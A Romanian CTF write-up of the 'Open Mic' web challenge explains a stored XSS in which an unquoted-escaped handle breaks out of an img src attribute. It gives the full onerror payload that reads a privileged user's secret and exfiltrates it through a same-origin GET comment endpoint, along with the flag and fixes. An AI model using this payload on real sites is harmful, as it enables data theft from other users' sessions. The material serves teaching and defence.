# Write-up: Iron Forge CTF - Open Mic (Stored XSS)
*[English version →](README.eng.md)*

<img width="1000" alt="Pagina principală Open Mic" src="./images/home.png" />

- **Eveniment:** Iron Forge CTF
- **Categorie:** Web
- **Dificultate:** Ușor
- **Puncte:** 150
- **Format flag:** `T43CTF{...}`

## Prezentarea challenge-ului

> Midnight Static, the community radio station, collects listener voicemails and plays the best ones on air. Leave a voicemail, save its private link, and ask the producer to give it a listen.
>
> Your mission: recover the producer's private on-air code.

Fiecare mesaj vocal are un **on-air handle** (pseudonim) și un **transcript**. După salvare poți apăsa **Request producer listen**: un „producător” (un Chromium headless) intră cu un cookie de sesiune privilegiat, îți deschide mesajul timp de 3 secunde și pleacă.

Handle-ul este salvat în baza de date și pus apoi într-un atribut HTML, cu escape doar pentru `<` și `>`. Ghilimelele duble ies din atribut, așa că putem adăuga un event handler care rulează în browserul producătorului și citește secretul.

**Hint-urile din timpul concursului:**
1. *„Look at how your on-air handle is embedded in the entry page source, not just how it looks rendered.”*
2. *„The studio display's code element is filled in for staff browsers. Comments are saved with `GET /voicemails/<id>/comments?body=...`”*

---

## Pasul 1: Explorarea aplicației

Creează un mesaj cu orice handle și transcript. Ești redirecționat la un URL privat de forma `/voicemails/<uuid>`. Nu există o listă publică a mesajelor, deci păstrează link-ul.

Trei lucruri de pe pagină contează:

- Un panou **Studio display** cu un element gol:
  ```html
  <code id="on-air-code"></code>
  ```
  Nota spune că *browserele din studio* văd aici codul live. Altfel spus, când producătorul deschide pagina, flag-ul stă în acest element.
- Butonul **Request producer listen** trimite browserul producătorului pe pagina noastră.
- Formularul de comentarii folosește **GET**:
  ```html
  <form action="/voicemails/<uuid>/comments" method="get">
  ```
  Un comentariu este doar o cerere către `/voicemails/<uuid>/comments?body=<text>`, pe care o poate face orice JavaScript de pe pagină.

Cookie-ul producătorului este `HttpOnly`, deci nu îl putem fura cu `document.cookie`. Nici nu avem nevoie de el: codul nostru rulează deja **în interiorul** sesiunii producătorului.

---

## Pasul 2: Găsirea punctului de injecție

În sursa paginii (`Ctrl+U`), titlul și transcriptul au escape corect. Handle-ul apare însă și într-o imagine-insignă:

```html
<img class="badge" alt="on-air badge" src="/badges/HANDLE.png">
```

Testăm cu handle-ul `x"y`:

```html
<img class="badge" alt="on-air badge" src="/badges/x"y.png">
```

`"` **nu** primește escape. Serverul folosește `html.escape(handle, quote=False)`: nu putem deschide tag-uri noi, pentru că `<` și `>` devin `&lt;` și `&gt;`, dar putem **închide atributul `src` și adăuga un atribut propriu** pe `<img>`-ul existent.

---

## Pasul 3: Confirmarea execuției JavaScript

Handle:

```text
x" onerror="alert(1)
```

HTML-ul generat:

```html
<img class="badge" alt="on-air badge" src="/badges/x" onerror="alert(1).png">
```

`/badges/x` nu există, deci imaginea nu se încarcă și `onerror` rulează fără niciun click. Payload-ul salvat rulează la fiecare deschidere a paginii, deci avem **stored XSS**.

Bot-ul închide automat dialogurile, așa că `alert()` e doar dovada. Trebuie să mutăm flag-ul undeva de unde îl putem citi.

---

## Pasul 4: Construirea payload-ului

Payload-ul are trei părți:

| Parte | Cod | Rol |
| --- | --- | --- |
| Ieșirea din atribut | `x" onerror="` | Închide `src` și deschide un event handler. |
| Citirea | `document.getElementById('on-air-code').textContent` | Citește flag-ul. Pentru noi e gol, iar pentru producător conține flag-ul. |
| Exfiltrarea | `new Image().src = location.pathname + '/comments?body=' + ...` | Salvează flag-ul ca un comentariu GET pe **același mesaj**. |

Template-ul adaugă `.png` după handle, așa că `//` de la final îl transformă într-un comentariu JavaScript.

Handle-ul final:

```text
x" onerror="new Image().src=location.pathname+'/comments?body='+document.getElementById('on-air-code').textContent//
```

De ce funcționează acest canal:
- Bot-ul blochează orice cerere către alte domenii, deci un webhook sau Burp Collaborator nu primește nimic. Endpoint-ul de comentarii e pe același origin, deci este permis.
- Când deschidem **noi** pagina, elementul e gol și serverul respinge comentariul gol. Comentariile rămân curate până vine producătorul.

---

## Pasul 5: Obținerea flag-ului

1. Lipește payload-ul în **On-air handle**, scrie orice transcript și apasă **Save voicemail**.
2. Apasă **Request producer listen**.
3. Așteaptă câteva secunde și dă refresh. Statusul trece prin `Queued → On air → Played`, iar un comentariu nou conține flag-ul:

<img width="760" alt="Flag-ul apare ca un comentariu" src="./images/solved.png" />

```text
T43CTF{the_producer_reads_every_handle}
```

> Script automat de rezolvare: [solve.py](./solve.py)
> ```bash
> python3 solve.py http://<instanta>:8080
> ```

---

## De ce funcționează și cum se repară

**Cauza:** escape-ul depinde de **context**. Escape pentru `<` și `>` ajunge pentru text între tag-uri, dar nu și în interiorul unui atribut, unde caracterul periculos este `"`.

**Remedieri:**

```python
html.escape(handle)          # quote=True e implicit: face escape și la " și '
```

- Folosește un template engine cu auto-escape contextual (Jinja2, React etc.) în loc de HTML construit cu f-string-uri.
- Adaugă un **Content Security Policy** fără `'unsafe-inline'`, care blochează handler-ele inline precum `onerror`.
- Nu afișa secrete în pagină pentru utilizatori privilegiați „just in case”. `HttpOnly` protejează cookie-ul, nu ce vede utilizatorul cu acel cookie.

---

## Rulare locală

```bash
docker compose up --build
# http://127.0.0.1:8080
python3 solve.py http://127.0.0.1:8080
```

Imaginea pornește de la `mcr.microsoft.com/playwright/python` și are nevoie de aproximativ 512 MB RAM pentru Chromium-ul bot-ului. Rulează aplicația doar local sau într-un mediu izolat, pentru că execută intenționat JavaScript-ul jucătorilor.
